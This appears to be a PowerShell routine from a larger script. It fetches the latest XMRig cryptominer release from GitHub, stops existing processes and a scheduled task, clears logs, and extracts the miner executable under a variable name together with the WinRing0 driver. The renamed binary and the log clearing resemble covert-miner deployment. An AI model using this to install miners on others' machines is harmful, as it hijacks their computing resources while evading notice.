function Invoke-XmrigDownload {
    $apiUrl = "https://api.github.com/repos/xmrig/xmrig/releases/latest"
    Write-Log "Fetching latest release info..."
    try {
        $release = Invoke-RestMethod -Uri $apiUrl -UserAgent "PowerShell" -Headers @{ "Accept" = "application/vnd.github+json" }
        $latestVersion = $release.tag_name
        Write-Log "Latest release: $latestVersion"
    } catch {
        Write-Log "Release API error: $($_.Exception.Message)" "ERROR"
        return
    }
    
    $localVersion = ""
    if (Test-Path $Global:VersionFile) {
        $localVersion = (Get-Content $Global:VersionFile -Raw).Trim()
    }
    if ($localVersion -eq $latestVersion) {
        Write-Log "Up to date. Skipping download."
        return
    }
    
    Write-Log "Stopping existing processes..."
    Stop-Process -Name $Global:CURRENT_NAME -Force -ErrorAction SilentlyContinue
    Stop-Process -Name $Global:OLD_NAME -Force -ErrorAction SilentlyContinue
    Unregister-ScheduledTask -TaskName $Global:TaskName -Confirm:$false -ErrorAction SilentlyContinue
    Clear-Logs
    
    $asset = $release.assets | Where-Object { $_.name -match "xmrig-.*-windows-x64\.zip$" } | Select-Object -First 1
    if (-not $asset) {
        Write-Log "Windows x64 asset not found" "ERROR"
        return
    }
    
    $zipPath = "$($Global:CURRENT_DIR.Trim())\download.zip"
    Write-Log "Downloading $($asset.name)..."
    try {
        Invoke-WebRequest -Uri $asset.browser_download_url -OutFile $zipPath -UseBasicParsing -UserAgent "PowerShell"
        Unblock-File -Path $zipPath -ErrorAction SilentlyContinue
        Write-Log "Download complete."
    } catch {
        Write-Log "Download failed: $($_.Exception.Message)" "ERROR"
        return
    }
    
    Write-Log "Extracting binaries..."
    try {
        Add-Type -AssemblyName System.IO.Compression.FileSystem
        $zip = [System.IO.Compression.ZipFile]::OpenRead($zipPath)
        $exeEntry = $zip.Entries | Where-Object { $_.Name -eq "xmrig.exe" }
        $sysEntry = $zip.Entries | Where-Object { $_.Name -eq "WinRing0x64.sys" }
        $targetExe = $Global:XmrigExe.Trim()
        $targetSys = $Global:SysDriver.Trim()
        
        if ($exeEntry) {
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($exeEntry, $targetExe, $true)
            Unblock-File -Path $targetExe -ErrorAction SilentlyContinue
            Write-Log "Extracted -> $($Global:CURRENT_NAME).exe"
        }
        if ($sysEntry) {
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($sysEntry, $targetSys, $true)
            Unblock-File -Path $targetSys -ErrorAction SilentlyContinue
            Write-Log "Extracted WinRing0x64.sys"
        }
        $zip.Dispose()
        Remove-Item $zipPath -Force
        Write-Log "Extraction complete."
    } catch {
        Write-Log "Extraction failed: $($_.Exception.Message)" "ERROR"
        return
    }
    
    if ((Test-Path $targetExe) -and (Test-Path $targetSys)) {
        Set-Content -Path $Global:VersionFile -Value $latestVersion -Encoding UTF8
        Write-Log "Version file updated: $latestVersion"
    }
}